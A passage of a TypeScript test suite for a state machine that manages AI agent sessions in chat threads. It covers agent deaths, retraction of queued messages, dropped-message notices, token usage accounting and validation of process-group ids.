      { kind: 'stopped', reason: 'shutdown', undelivered: 1, dropped: 2, unread: 1 },
    ]);
    assert.deepEqual(waitingIds(play), ['m-4']);
  });

  it('are named nowhere in a thread that is gone', () => {
    const play = handedTurn(2);
    play.play(threadGone, turnEnd('interrupted'));
    assert.deepEqual(said(play.send(ended)), []);
    assert.equal(play.state.unread, undefined);
  });
});

describe('an agent whose stream of events ends in the middle of a turn', () => {
  for (const build of [running, waiting]) {
    const stage = build().stage;
    it(`has died as far as the owner is concerned, in ${stage}: the death is told without a reason, and the conversation can be continued`, () => {
      const play = build();
      play.send(text('half an answer'));
      const open = play.state.approvals.length;
      const effects = play.send(ended);
      assert.equal(
        words(effects),
        `${open > 0 ? 'decide:cancelled ' : ''}done:interrupted stop:tick stop:idle stop:turn say:agent_died slot_release`,
      );
      // No driver said why, so the word has no text of one. It is kept across a restart and
      // calls the owner, as for any death.
      assert.deepEqual(sayOf(effects, 'agent_died'), {
        type: 'say',
        what: diedOf(''),
        durable: true,
        mention: true,
      });
      assert.equal(play.stage, 'dormant');
      assert.equal(play.state.agent, 'none');
      assert.equal('turnOpen' in play.state.record, false);
      assert.equal(play.state.died, undefined);
      // The owner continues, and the conversation the agent had announced is resumed.
      assert.equal(words(play.send(resume)), 'slot_request activity');
      assert.deepEqual(of(play.send(granted), 'agent_open'), [{ type: 'agent_open', resume: AGENT_SESSION }]);
    });
  }

  it('is told with the messages the agent may not have read', () => {
    const play = handedTurn(2);
    assert.deepEqual(said(play.send(ended)), [{ ...diedOf(''), unread: 2 }]);
  });

  it('loses no conversation: the session rests, also where the agent had announced none', () => {
    const play = played(opening(), opened);
    assert.equal(play.state.record.agentSessionId, undefined);
    assert.deepEqual(said(play.send(ended)), [diedOf('')]);
    assert.equal(play.stage, 'dormant');
  });

  it('opens nothing again by itself', () => {
    const play = running();
    const effects = play.send(ended);
    assert.deepEqual(of(effects, 'slot_request'), []);
    assert.deepEqual(of(effects, 'agent_open'), []);
  });

  it('is the stop where a stop was under way, and the death the driver reported where one was', () => {
    assert.deepEqual(said(stopping().send(ended)), [stoppedWith(0)]);
    assert.deepEqual(said(played(running(), fatal(true, 'out of memory')).send(ended)), [
      diedOf('out of memory'),
    ]);
  });

  it('says nothing where no turn was in progress: the agent ended between turns, or while it was closing', () => {
    for (const build of [idle, closing]) {
      const play = build();
      assert.deepEqual(said(play.send(ended)), []);
      assert.equal(play.stage, 'dormant');
    }
  });
});

/**
 * Every word that tells the owner of messages the session keeps for later, said with and without
 * a message to keep: the word, how it comes to be said, and how many messages it then counts.
 */
const KEEPING: readonly [kind: Saying['kind'], when: string, produce: () => SessionEffect[], kept: number][] =
  [
    ['cannot_continue', 'a reply to a conversation that is lost', () => failed().send(reply('m-2')), 1],
    [
      'cannot_continue',
      'a second reply to a conversation that is lost',
      () => played(failed(), reply('m-2')).send(reply('m-3')),
      2,
    ],
    [
      'cannot_continue',
      'a continue in a conversation that is lost and keeps a message',
      () => played(failed(), reply('m-2')).send(resume),
      1,
    ],
    [
      'cannot_continue',
      'a continue in a conversation that is lost and keeps none',
      () => failed().send(resume),
      0,
    ],
    [
      'daily_cap',
      'a reply on a day whose cap is used up',
      () => {
        const play = idle();
        play.tokensToday = LIMITS.dailyTokenCap;
        return play.send(reply('m-2'));
      },
      1,
    ],
    [
      'daily_cap',
      'a continue on a day whose cap is used up, with nothing waiting',
      () => {
        const play = idle();
        play.tokensToday = LIMITS.dailyTokenCap;
        return play.send(resume);
      },
      0,
    ],
    [
      'open_failed',
      'an agent that cannot be opened for two messages',
      () => played(opening(), reply('m-2')).send({ type: 'open_failed', message: 'no such binary' }),
      2,
    ],
    [
      'agent_died',
      'an agent that died while a reply waited',
      () => played(running(), fatal(true), reply('m-2')).send(ended),
      1,
    ],
    ['stopped', 'a shutdown that finds a task waiting for a slot', () => queued().send(stop('shutdown')), 1],
  ];

describe('a word about messages the session keeps', () => {
  for (const [kind, when, produce, kept] of KEEPING) {
    const how = kept > 0 ? `counts ${kept} and is kept across a restart` : 'counts none';
    it(`${kind}, when ${when}: ${how}`, () => {
      const effect = sayOf(produce(), kind);
      const { what } = effect;
      const counted = 'undelivered' in what ? what.undelivered : 'kept' in what ? what.kept : undefined;
      assert.equal(counted, kept);
      if (kept > 0) assert.equal(effect.durable, true);
    });
  }

  it('is not kept across a restart where it counts none and is no word that is always kept', () => {
    for (const [kind, when, produce, kept] of KEEPING) {
      if (kept > 0 || kind === 'open_failed' || kind === 'agent_died' || kind === 'stopped') continue;
      assert.equal(sayOf(produce(), kind).durable, false, `${kind} when ${when}`);
    }
  });

  it('comes with the record that holds the message: one answer of reduce, so one write', () => {
    // A reply to a conversation that is lost has its receipt. Should the process go away before
    // the word is posted, the record holds the reply and the store holds the word.
    const play = failed();
    const { state, effects } = reduce(play.state, reply('m-2'), play.ctx());
    assert.deepEqual(
      state.record.waiting.map((waits) => waits.id),
      ['m-2'],
    );
    assert.equal(state.record.phase, 'failed');
    assert.deepEqual(effects, [
      { type: 'say', what: { kind: 'cannot_continue', undelivered: 1 }, durable: true, mention: false },
    ]);
  });
});

describe('a thread that is gone', () => {
  it('keeps no message that arrives for it while the agent is being opened, also where the agent cannot be opened', () => {
    const play = opening();
    for (const input of [threadGone, stop('thread_gone')]) {
      const failing = played(opening(), input, reply('m-2'));
      assert.deepEqual(waitingIds(failing), ['m-2']);
      const effects = failing.send({ type: 'open_failed', message: 'no such binary' });
      assert.equal(words(effects), 'done:interrupted stop:tick slot_release');
      assert.deepEqual(waitingIds(failing), []);
      assert.equal(failing.stage, 'dormant');
      // So it is where the agent opens and is closed again.
      const closed = played(opening(), input, reply('m-2'), opened);
      assert.deepEqual(said(closed.send(ended)), []);
      assert.deepEqual(waitingIds(closed), []);
      assert.equal(closed.stage, 'dormant');
    }
    // In a thread that is there, the message stays behind the failure and is told.
    play.send(reply('m-2'));
    const told = play.send({ type: 'open_failed', message: 'no such binary' });
    assert.deepEqual(said(told), [{ kind: 'open_failed', message: 'no such binary', undelivered: 2 }]);
    assert.deepEqual(waitingIds(play), ['m-1', 'm-2']);
  });

  it('keeps none where a shutdown or a stop of the owner follows it', () => {
    for (const later of ['shutdown', 'owner'] as const) {
      const play = played(opening(), threadGone, stop(later), reply('m-2'));
      assert.deepEqual(said(play.send({ type: 'open_failed', message: 'no such binary' })), [], later);
      assert.deepEqual(waitingIds(play), [], later);
    }
  });
});

// ----------------------------------------------------------------------------- a project that is gone

/**
 * Sessions at rest, as a start finds them after their project went out of the configuration:
 * how each came to rest, and how many messages of the owner wait in it.
 */
const STRANDED: readonly [how: string, build: () => Play, owners: number][] = [
  ['a new session in which nothing waits', () => dormant(), 0],
  ['a session with a conversation in which nothing waits', () => known(), 0],
  ['a session in which two messages wait', () => resting('m-1', 'm-2'), 2],
  ['a session whose first message a shutdown kept', () => played(queued(), stop('shutdown')), 1],
  [
    'a session whose reply the cap of a day kept',
    () => {
      const play = known();
      play.tokensToday = LIMITS.dailyTokenCap;
      return played(play, reply('m-2'));
    },
    1,
  ],
  [
    'a session whose agent could not be opened for two messages',
    () => played(opening(), reply('m-2'), { type: 'open_failed', message: 'no such directory' }),
    2,
  ],
  ['a session in which the continue message alone waits', () => continueWaiting(), 0],
  ['a session in which the continue message waits in front of a message', () => continueWaiting('m-2'), 1],
  ['a session whose conversation is lost', () => failed(), 0],
  [
    'a session whose conversation is lost and in which a message waits',
    () => played(failed(), reply('m-2')),
    1,
  ],
];

describe('a project that is gone', () => {
  for (const [how, build, owners] of STRANDED) {
    it(`${how}: everything that waits is dropped, and one word says that ${owners} messages of the owner went`, () => {
      const play = build();
      const before = play.state;
      assert.ok(before.stage === 'dormant' || before.stage === 'failed', how);
      assert.equal(owned(before.record.waiting).length, owners, how);
      play.pass(MINUTE);
      const effects = play.send(projectGone);
      // The word is all the input does, and it is kept across a restart exactly where it names a message.
      assert.deepEqual(effects, [
        {
          type: 'say',
          what: { kind: 'project_gone', dropped: owners },
          durable: owners > 0,
          mention: false,
        },
      ]);
      assert.deepEqual(waitingIds(play), []);
      // The session is what it was, without what waited: its conversation, its mode, its stage.
      assert.deepEqual(play.state, {
        ...before,
        record: { ...before.record, waiting: [], activeAt: play.now },
      });
      assert.equal(invariantProblem(play.state), undefined);
    });
  }

  it('is said again for whatever comes later, with nothing left to drop, and starts nothing on any day', () => {
    for (const capped of [false, true]) {
      const play = resting('m-1', 'm-2');
      if (capped) play.tokensToday = LIMITS.dailyTokenCap;
      const answers: SessionEffect[][] = [projectGone, projectGone, projectGone].map((input) =>
        play.send(input),
      );
      assert.deepEqual(
        answers.map((effects) => words(effects)),
        ['say:project_gone', 'say:project_gone', 'say:project_gone'],
      );
      assert.deepEqual(
        answers.map((effects) => sayOf(effects, 'project_gone').what.dropped),
        [2, 0, 0],
      );
      assert.equal(play.stage, 'dormant');
      assert.equal(
        play.effects.some((effect) => effect.type === 'slot_request' || effect.type === 'agent_open'),
        false,
      );
    }
  });

  it('counts the messages of the owner and not the continue message, which goes with them without a word of its own', () => {
    const play = continueWaiting('m-2', 'm-3');
    assert.deepEqual(waitingIds(play), ['msg-w', 'm-2', 'm-3']);
    assert.deepEqual(said(play.send(projectGone)), [{ kind: 'project_gone', dropped: 2 }]);
    assert.deepEqual(waitingIds(play), []);
    // The conversation the continue message was made for is still the record's.
    assert.equal(play.state.record.agentSessionId, AGENT_SESSION);
  });

  it('leaves the thread to go on from where it was once its project is back: with its conversation, and without what was dropped', () => {
    const play = known();
    play.tokensToday = LIMITS.dailyTokenCap;
    play.play(reply('m-2'), projectGone);
    play.tokensToday = 0;
    assert.deepEqual(waitingIds(play), []);
    // A reply now is all that waits for the agent, which is opened to resume the conversation.
    play.play(reply('m-3'), granted);
    assert.deepEqual(of(play.effects, 'agent_open').at(-1), { type: 'agent_open', resume: AGENT_SESSION });
    assert.deepEqual(sent(play.send(opened)), ['m-3']);
  });

  it('is told to a session that is not at rest without changing anything: it is logged, and what waits goes on waiting', () => {
    for (const example of EXAMPLE_NAMES) {
      const play = EXAMPLES[example]();
      if (play.stage === 'dormant' || play.stage === 'failed') continue;
      // A message waits wherever the stage lets one wait.
      if (['queued', 'opening', 'closing'].includes(play.stage)) play.send(reply('m-2'));
      const before = play.state;
      play.pass(MINUTE);
      const effects = play.send(projectGone);
      assert.deepEqual(
        effects,
        [
          {
            type: 'log',
            level: 'warn',
            message: 'a session that is not at rest was told that its project is gone',
            fields: { stage: before.stage },
          },
        ],
        example,
      );
      // It stands for what the owner did, so the session was active just now; nothing else changed.
      assert.deepEqual(play.state, { ...before, record: { ...before.record, activeAt: play.now } }, example);
    }
  });
});

/** A task whose first message chose automatic mode, in a project. */
const AUTO: Setup = { record: { mode: 'auto', project: 'project' } };

/**
 * A session in automatic mode in every stage in which the message it began with can wait, its
 * control card posted: the stage, and how the session came to it. Then what taking that message
 * back leads to: the stage afterwards, and the effects that follow the word about it.
 */
const BEGUN: readonly [stage: Stage, how: string, build: () => Play, after: Stage, then: string][] = [
  [
    'dormant',
    'begun on a day whose cap is used up',
    () => {
      const play = dormant(AUTO);
      play.tokensToday = LIMITS.dailyTokenCap;
      return played(play, begin(), { type: 'posted', slot: 'control', ref: ref(CONTROL_TS) });
    },
    'dormant',
    'redraw_control',
  ],
  [
    'queued',
    'waiting for a slot',
    () => queued(AUTO),
    'dormant',
    'slot_release done:cancelled stop:tick redraw_control',
  ],
  ['opening', 'its agent being opened', () => opening(AUTO), 'opening', 'redraw_control activity'],
  [
    'closing',
    'the cap of the day closing its agent',
    () => {
      const play = opening(AUTO);
      play.tokensToday = LIMITS.dailyTokenCap;
      return played(play, opened);
    },
    'closing',
    'redraw_control',
  ],
  [
    'closing',
    'a shutdown closing the agent it found opening',
    () => played(opening(AUTO), stop('shutdown'), opened),
    'closing',
    'redraw_control',
  ],
  [
    'failed',
    'its agent having died before it was handed anything',
    () => {
      const play = opening(AUTO);
      play.tokensToday = LIMITS.dailyTokenCap;
      return played(play, opened, announced, fatal(false), ended);
    },
    'failed',
    'redraw_control',
  ],
];

describe('retract', () => {
  it('removes the one message with that id and keeps the order of the others', () => {
    const play = queued();
    play.play(reply('m-2'), reply('m-3'));
    assert.deepEqual(said(play.send({ type: 'retract', messageId: 'm-2' })), [
      { kind: 'retracted', dropped: 0 },
    ]);
    assert.deepEqual(waitingIds(play), ['m-1', 'm-3']);
  });

  for (const [stage, how, build, after, then] of BEGUN) {
    const where = `${stage}, ${how}`;
    for (const replies of [[], ['m-2', 'm-3']]) {
      const behind = replies.length === 0 ? 'alone' : `and the ${replies.length} replies behind it`;
      it(`takes back the start of a task with its first message, ${behind}, in a session that is ${where}`, () => {
        const play = build();
        for (const id of replies) play.send(reply(id));
        assert.equal(play.stage, stage);
        assert.deepEqual(waitingIds(play), ['m-1', ...replies]);
        assert.deepEqual(play.state.record.waiting[0], firstMessage('m-1'));
        const { agent: chosen, project, cwd } = play.state.record;
        const from = play.steps.length;
        const effects = play.send(retract('m-1'));

        // Everything that waits goes with the message, and the owner is told how many others.
        assert.equal(words(effects), `say:retracted ${then}`);
        assert.deepEqual(sayOf(effects, 'retracted'), {
          type: 'say',
          what: { kind: 'retracted', dropped: replies.length },
          durable: false,
          mention: false,
        });
        assert.deepEqual(waitingIds(play), []);
        assert.equal(play.stage, after);
        // The mode that was chosen for the task goes with it, and the control card shows that.
        assert.equal(play.state.record.mode, 'ask');
        assert.deepEqual(play.state.controlDrawn, { mode: 'ask' });
        // The agent, the project and the directory stay.
        const { record } = play.state;
        assert.deepEqual([record.agent, record.project, record.cwd], [chosen, project, cwd]);

        // Whatever follows, nothing of that task reaches an agent: a later reply is all its
        // agent is handed, and `ask` is the only mode the agent is told.
        play.tokensToday = 0;
        if (play.state.agent === 'opening') play.send(opened);
        if (play.state.agent === 'closing') play.send(ended);
        play.send(reply('m-9'));
        if (play.stage === 'failed') play.send(fresh);
        if (play.stage === 'queued') play.play(granted, opened);
        const since = play.steps.slice(from).flatMap((step) => step.effects);
        assert.deepEqual(sent(since), ['m-9']);
        assert.equal(play.stage, 'running');
        assert.deepEqual([...new Set(of(since, 'agent_set_mode').map((effect) => effect.mode))], ['ask']);
      });
    }

    it(`takes a reply back alone in a session that is ${where}: the others and the mode stay as they are`, () => {
      const play = played(build(), reply('m-2'), reply('m-3'));
      const before = play.state;
      const effects = play.send(retract('m-2'));
      assert.deepEqual(effects, [
        { type: 'say', what: { kind: 'retracted', dropped: 0 }, durable: false, mention: false },
      ]);
      assert.deepEqual(play.state, {
        ...before,
        record: { ...before.record, waiting: [firstMessage('m-1'), message('m-3')], activeAt: play.now },
      });
      assert.equal(play.state.record.mode, 'auto');
    });
  }

  it('takes the mode back to ask also where the owner switched it after the session began', () => {
    // The session began in `ask`, and the owner pressed the button for automatic mode while the
    // task waited: the button belonged to the task that is taken back.
    const play = queued();
    play.send(setMode('auto'));
    assert.equal(play.state.record.mode, 'auto');
    const effects = play.send(retract('m-1'));
    assert.equal(words(effects), 'say:retracted slot_release done:cancelled stop:tick redraw_control');
    assert.equal(play.state.record.mode, 'ask');
    assert.deepEqual(play.state.controlDrawn, { mode: 'ask' });

    // When the mode takes effect was said of the mode before, and is forgotten with it.
    const applied = opening(AUTO);
    applied.send({ type: 'mode_applied', when: 'next_turn' });
    applied.send(retract('m-1'));
    assert.equal(applied.state.modeApplies, undefined);

    // A session in `ask` stays in `ask`, and nothing is drawn again for it.
    const asking = queued();
    assert.equal(words(asking.send(retract('m-1'))), 'say:retracted slot_release done:cancelled stop:tick');
    assert.equal(asking.state.record.mode, 'ask');

    // A control card that is still on its way is drawn again when it arrives.
    const unposted = played(dormant(AUTO), begin());
    assert.equal(words(unposted.send(retract('m-1'))), 'say:retracted slot_release done:cancelled stop:tick');
    assert.equal(unposted.state.record.mode, 'ask');
    assert.deepEqual(unposted.send({ type: 'posted', slot: 'control', ref: ref(CONTROL_TS) }), [
      { type: 'redraw_control' },
    ]);
  });

  it('tells the message a session began with by the choices it carries, not by its place', () => {
    // The first message was handed over long ago, and the replies of a later day were left
    // behind: the one at the head of the list is a reply like the others, and is taken back alone.
    const play = played(resting('m-1', 'm-2', 'm-3'), setMode('auto'));
    assert.deepEqual(said(play.send(retract('m-1'))), [{ kind: 'retracted', dropped: 0 }]);
    assert.deepEqual(waitingIds(play), ['m-2', 'm-3']);
    assert.equal(play.state.record.mode, 'auto');
    // A first message that a stop or a restart left behind keeps its choices, and is still the
    // start of its task.
    const left = new Play(recordOf({ mode: 'auto', waiting: [firstMessage('m-1'), message('m-2')] }));
    assert.deepEqual(said(left.send(retract('m-1'))), [{ kind: 'retracted', dropped: 1 }]);
    assert.deepEqual(waitingIds(left), []);
    assert.equal(left.state.record.mode, 'ask');
    // So is a message with choices that does not stand at the head: what waits in front of it
    // goes with it as well.
    const behind = new Play(
      recordOf({ mode: 'auto', waiting: [message('m-0'), firstMessage('m-1'), message('m-2')] }),
    );
    assert.deepEqual(said(behind.send(retract('m-1'))), [{ kind: 'retracted', dropped: 2 }]);
    assert.deepEqual(waitingIds(behind), []);
    assert.equal(behind.state.record.mode, 'ask');
    // That a message carries choices is what counts, whatever they read as.
    const blank = new Play(
      recordOf({ mode: 'auto', waiting: [{ ...message('m-1'), directives: '' }, message('m-2')] }),
    );
    assert.deepEqual(said(blank.send(retract('m-1'))), [{ kind: 'retracted', dropped: 1 }]);
    assert.deepEqual(waitingIds(blank), []);
    assert.equal(blank.state.record.mode, 'ask');
  });

  it('takes nothing back with a first message that was handed over', () => {
    // The first message reached the agent with the first turn. A reply waits while that turn is
    // being stopped: the retraction of the first message finds nothing, and the reply stays.
    const play = played(stopping(AUTO), reply('m-2'));
    const before = play.state;
    assert.deepEqual(play.send(retract('m-1')), []);
    assert.deepEqual(play.state, before);
    assert.deepEqual(waitingIds(play), ['m-2']);
    assert.equal(play.state.record.mode, 'auto');
  });

  it('takes a message back wherever it waits', () => {
    const builds: [string, () => Play][] = [
      ['opening', () => played(opening(), reply('m-2'))],
      ['closing', () => played(closing(), reply('m-2'))],
      ['stopping', () => played(stopping(), reply('m-2'))],
      ['dormant', () => new Play(recordOf({ waiting: [message('m-2')] }))],
      ['failed', () => played(failed(), reply('m-2'))],
    ];
    for (const [where, build] of builds) {
      const play = build();
      const stage = play.stage;
      assert.equal(words(play.send({ type: 'retract', messageId: 'm-2' })), 'say:retracted', where);
      assert.equal(waitingIds(play).includes('m-2'), false, where);
      assert.equal(play.stage, stage, where);
    }
  });
});

describe('events of the agent', () => {
  it('remember the conversation the agent announces, and the one it announces after that', () => {
    for (const build of [running, waiting, idle, closing, stopping]) {
      const play = build();
      assert.equal(play.state.record.agentSessionId, AGENT_SESSION);
      play.send(agent({ type: 'session', agentSessionId: 'agent-session-2', model: MODEL }));
      assert.equal(play.state.record.agentSessionId, 'agent-session-2');
      for (const id of ['', undefined, 7, null]) {
        play.send(agent({ type: 'session', agentSessionId: untyped<string>(id), model: MODEL }));
      }
      assert.equal(play.state.record.agentSessionId, 'agent-session-2');
    }
  });

  it('are applied to the turn in progress, and redraw the activity message', () => {
    const play = running();
    assert.deepEqual(play.send(text('Looking at the file.')), [{ type: 'activity' }]);
    assert.deepEqual(play.send(agent({ type: 'step', id: 'tool-1', phase: 'start', label: 'Read a.ts' })), [
      { type: 'activity' },
    ]);
    assert.deepEqual(
      play.send(agent({ type: 'step', id: 'tool-1', phase: 'end', label: 'Read a.ts', ok: false })),
      [{ type: 'activity' }],
    );
    const turn = play.state.turn;
    assert.ok(turn);
    assert.equal(turn.note, 'Looking at the file.');
    assert.deepEqual(turn.steps, [{ label: 'Read a.ts', status: 'failed' }]);
    assert.deepEqual(turn.totals, { steps: 1, failed: 1 });
    // A turn that started is a turn that is known already.
    const before = play.state;
    assert.deepEqual(play.send(agent({ type: 'turn_start' })), []);
    assert.equal(play.state, before);
  });

  it('are applied to a turn that is being stopped, and to nothing when the agent closes without a turn', () => {
    const cut = stopping();
    assert.deepEqual(cut.send(text('Still writing.')), [{ type: 'activity' }]);
    assert.deepEqual(cut.state.turn?.answer, ['Still writing.']);

    const between = closing();
    const before = between.state;
    assert.deepEqual(between.play(text('A late word.'), agent({ type: 'turn_start' })), []);
    assert.deepEqual(
      between.send(agent({ type: 'step', id: 'tool-1', phase: 'start', label: 'Read a.ts' })),
      [],
    );
    assert.equal(between.state, before);
    assert.equal(between.state.turn, undefined);
  });

  it('are logged by type and stage where the session has no agent, and change nothing', () => {
    for (const build of [dormant, queued, opening, failed]) {
      for (const event of [
        announced,
        agent({ type: 'turn_start' }),
        text('a word'),
        completed,
        fatal(false, 'a death'),
      ]) {
        const play = build();
        const before = play.state;
        const type = event.type === 'agent' ? event.event.type : '';
        assert.deepEqual(play.send(event), [
          {
            type: 'log',
            level: 'warn',
            message: 'an event of an agent the session does not have',
            fields: { event: type, stage: play.stage },
          },
        ]);
        assert.equal(play.state, before);
      }
      const end = build();
      assert.deepEqual(end.send(ended), [
        {
          type: 'log',
          level: 'warn',
          message: 'the end of an agent the session does not have',
          fields: { stage: end.stage },
        },
      ]);
    }
  });

  it('that are none of the known ones are logged by name, and never quoted', () => {
    const play = running();
    assert.deepEqual(play.send(agent(untyped<AgentEvent>({ type: 'thinking', text: 'a secret thought' }))), [
      {
        type: 'log',
        level: 'warn',
        message: 'an event of the agent that is none of the known ones',
        fields: { event: 'thinking', stage: 'running' },
      },
    ]);
    const odd = play.send(agent(untyped<AgentEvent>({ type: 'a secret thought' })));
    assert.equal(only(of(odd, 'log'), 'log line').fields?.event, '(not a name)');
  });

  it('take a conversation for lost only when the fatal event says in so many words that it cannot be resumed', () => {
    // A driver that leaves the word out has not said that the conversation is gone: the next resume finds out.
    for (const resumable of [true, undefined, null, 'false', 0]) {
      const play = running();
      play.send(agent(untyped<AgentEvent>({ type: 'fatal', message: 'the process exited', resumable })));
      assert.deepEqual(
        play.state.died,
        { message: 'the process exited', lost: false },
        `resumable: ${String(resumable)}`,
      );
      play.send(ended);
      assert.equal(play.stage, 'dormant', `resumable: ${String(resumable)}`);
    }
    const lost = running();
    lost.play(fatal(false), ended);
    assert.equal(lost.stage, 'failed');
  });
});

describe('usage', () => {
  it('is added to the turn, to the record and to the day, cached input at a tenth', () => {
    const play = running();
    const effects = play.send(
      agent({ type: 'usage', inputTokens: 1200, outputTokens: 340, cachedInputTokens: 1000, costUsd: 0.25 }),
    );
    // Output, input that was not cached, and a tenth of what was.
    assert.deepEqual(effects, [{ type: 'usage', tokens: 340 + 200 + 100 }]);
    play.send(agent({ type: 'usage', inputTokens: 300, outputTokens: 60 }));
    const turn = play.state.turn;
    assert.ok(turn);
    assert.deepEqual(
      [turn.inputTokens, turn.cachedInputTokens, turn.outputTokens, turn.costUsd],
      [1500, 1000, 400, 0.25],
    );
    const { inputTokens, outputTokens, costUsd } = play.state.record;
    assert.deepEqual([inputTokens, outputTokens, costUsd], [1500, 400, 0.25]);
  });

  it('counts what is no whole number of at least zero as zero', () => {
    const play = running();
    const before = play.state;
    for (const usage of [
      { inputTokens: -5, outputTokens: 1.5 },
      { inputTokens: Number.NaN, outputTokens: Number.POSITIVE_INFINITY, costUsd: -1 },
      { inputTokens: '100', outputTokens: null, cachedInputTokens: 50, costUsd: Number.NaN },
      {},
    ]) {
      const effects = play.send(agent(untyped<AgentEvent>({ type: 'usage', ...usage })));
      assert.deepEqual(effects, [{ type: 'usage', tokens: 0 }], JSON.stringify(usage));
    }
    // Nothing was added, so nothing changed: not even the record is another one.
    assert.equal(play.state, before);
  });

  it('counts in every stage: between turns and while the agent closes for the record and the day', () => {
    for (const build of [idle, closing]) {
      const play = build();
      const effects = play.send(agent({ type: 'usage', inputTokens: 10, outputTokens: 5 }));
      assert.deepEqual(effects, [{ type: 'usage', tokens: 15 }]);
      assert.deepEqual([play.state.record.inputTokens, play.state.record.outputTokens], [10, 5]);
      assert.equal(play.state.turn, undefined);
    }
    // Where no agent is known the event is unexpected, and the tokens were used all the same.
    for (const build of [dormant, queued, opening, failed]) {
      const play = build();
      const effects = play.send(agent({ type: 'usage', inputTokens: 10, outputTokens: 5 }));
      assert.equal(words(effects), 'usage log:warn');
      assert.deepEqual(effects[0], { type: 'usage', tokens: 15 });
      assert.deepEqual([play.state.record.inputTokens, play.state.record.outputTokens], [10, 5]);
    }
  });

  it('keeps the counts of the record whole and bounded, whatever the record held', () => {
    const play = running({
      record: {
        inputTokens: Number.MAX_SAFE_INTEGER - 1,
        outputTokens: untyped<number>('many'),
        costUsd: -3,
      },
    });
    play.send(agent({ type: 'usage', inputTokens: 10, outputTokens: 5, costUsd: 0.5 }));
    const { inputTokens, outputTokens, costUsd } = play.state.record;
    assert.deepEqual([inputTokens, outputTokens, costUsd], [Number.MAX_SAFE_INTEGER, 5, 0.5]);

    // A count below zero, or one that is no whole number, is no count: the sum starts from zero.
    const below = running({ record: { inputTokens: -5, outputTokens: 2.5 } });
    below.send(agent({ type: 'usage', inputTokens: 10, outputTokens: 5 }));
    assert.deepEqual([below.state.record.inputTokens, below.state.record.outputTokens], [10, 5]);
  });
});

describe('process groups', () => {
  it('are stored with the time they were read while the agent is open or closing', () => {
    for (const build of [running, waiting, idle, closing, stopping]) {
      const play = build();
      play.pass(MINUTE);
      assert.deepEqual(play.send({ type: 'groups', groups: [4242, 4243], readAt: play.now - SECOND }), []);
      assert.deepEqual(play.state.record.processGroups, [4242, 4243]);
      assert.equal(play.state.record.processGroupsAt, play.now - SECOND);
    }
  });

  it('are not stored for a session without an agent', () => {
    for (const build of [dormant, queued, opening, failed]) {
      const play = build();
      const before = play.state;
      assert.deepEqual(play.send({ type: 'groups', groups: [4242], readAt: play.now }), []);
      assert.equal(play.state, before);
    }
  });

  it('are integers of at least two, each once: nothing else is ever stored, so nothing else is ever killed', () => {
    const play = running();
    play.send({
      type: 'groups',
      groups: untyped<number[]>([0, 1, -4242, 2.5, 4242, 4242, '77', null, 2]),
      readAt: play.now,
    });
    assert.deepEqual(play.state.record.processGroups, [4242, 2]);
    const before = play.state;
    for (const input of [
      { type: 'groups', groups: [4243], readAt: Number.NaN },
      { type: 'groups', groups: '4243', readAt: play.now },
      { type: 'groups', groups: undefined, readAt: play.now },
    ]) {
      assert.deepEqual(play.send(untyped<SessionInput>(input)), []);
      assert.equal(play.state, before);
    }
  });

  it('are emptied when the agent has ended, and the time they were read goes with them', () => {
    for (const build of [running, waiting, idle, closing, stopping]) {
      const play = build();
      play.send({ type: 'groups', groups: [4242], readAt: play.now });
      assert.equal(play.state.record.processGroupsAt, play.now);
      play.send(ended);
      assert.deepEqual(play.state.record.processGroups, []);
      assert.equal('processGroupsAt' in play.state.record, false);
    }
    // A reading that found no group left its time all the same, and that goes as well.
    const none = running();
    none.send({ type: 'groups', groups: [], readAt: none.now });
    assert.equal(none.state.record.processGroupsAt, none.now);
    none.send(ended);
    assert.equal('processGroupsAt' in none.state.record, false);
    // An agent whose groups were never read leaves nothing to remove.
    const unread = closing();
    const record = unread.state.record;
    unread.send(ended);
    assert.deepEqual(unread.state.record, { ...record, phase: 'dormant' });
  });
});

describe('the places of the cards', () => {
  it('remembers where the control card is, and redraws it when the mode changed while it was on its way', () => {
    const play = dormant();
    play.send(begin());
    assert.deepEqual(play.send({ type: 'posted', slot: 'control', ref: ref(CONTROL_TS) }), []);
    assert.equal(play.state.record.controlTs, CONTROL_TS);

    const switched = dormant();
    switched.send(begin());
    // The card is not posted yet: there is nothing to redraw, and the card that arrives is the old one.
    assert.deepEqual(switched.send(setMode('auto')), [{ type: 'activity' }]);
    assert.deepEqual(switched.state.controlDrawn, { mode: 'ask' });
    assert.deepEqual(switched.send({ type: 'posted', slot: 'control', ref: ref(CONTROL_TS) }), [
      { type: 'redraw_control' },
    ]);
    assert.deepEqual(switched.state.controlDrawn, { mode: 'auto' });
    assert.equal(switched.state.record.controlTs, CONTROL_TS);
  });

  it('remembers where the activity message is while one is shown, and not afterwards', () => {
    const play = dormant();
    play.send(begin());
    assert.deepEqual(play.send({ type: 'posted', slot: 'activity', ref: ref(ACTIVITY_TS) }), []);
    assert.equal(play.state.record.activityTs, ACTIVITY_TS);

    const late = idle();
    const before = late.state;
    assert.deepEqual(late.send({ type: 'posted', slot: 'activity', ref: ref(OTHER_TS) }), []);
    assert.equal(late.state, before);
  });

  it('takes no place from what is no place', () => {
    const play = queued();
    const before = play.state;
    for (const place of [
      undefined,
      null,
      {},
      { channel: CHANNEL },
      { channel: '', ts: CARD_TS },
      { channel: 7, ts: 7 },
    ]) {
      const effects = play.send(untyped<SessionInput>({ type: 'posted', slot: 'control', ref: place }));
      assert.equal(words(effects), 'log:warn');
      assert.equal(play.state, before);
    }
  });

  it('stores the place of a card as a conversation and a timestamp, and nothing else the report carries', () => {
    const play = running();
    play.send(ask(requestOf('Bash')));
    const id = approvalId(play);
    const reported = untyped<MessageRef>({ ...ref(CARD_TS), text: 'not part of a place' });
    const effects = play.send({ type: 'posted', slot: { approval: id }, ref: reported });
    assert.deepEqual(only(of(effects, 'put_approval'), 'record stored').record.message, ref(CARD_TS));
    assert.deepEqual(openApproval(play).record.message, ref(CARD_TS));
  });
});

describe('send_failed', () => {
  it('tells the owner to send again once per agent, and not at all while the session is being stopped', () => {
    const play = running();
    assert.deepEqual(said(play.send({ type: 'send_failed', id: 'm-1' })), [{ kind: 'send_again' }]);
    assert.deepEqual(play.send({ type: 'send_failed', id: 'm-2' }), []);
    play.play(fatal(true), { type: 'send_failed', id: 'm-3' });
    assert.equal(of(play.effects, 'say').filter((effect) => effect.what.kind === 'send_again').length, 1);

    // The agent has ended: what was told belongs to it, and the next agent starts anew.
    play.send(ended);
    assert.equal(play.state.resendTold, undefined);
    play.play(resume, granted, opened);
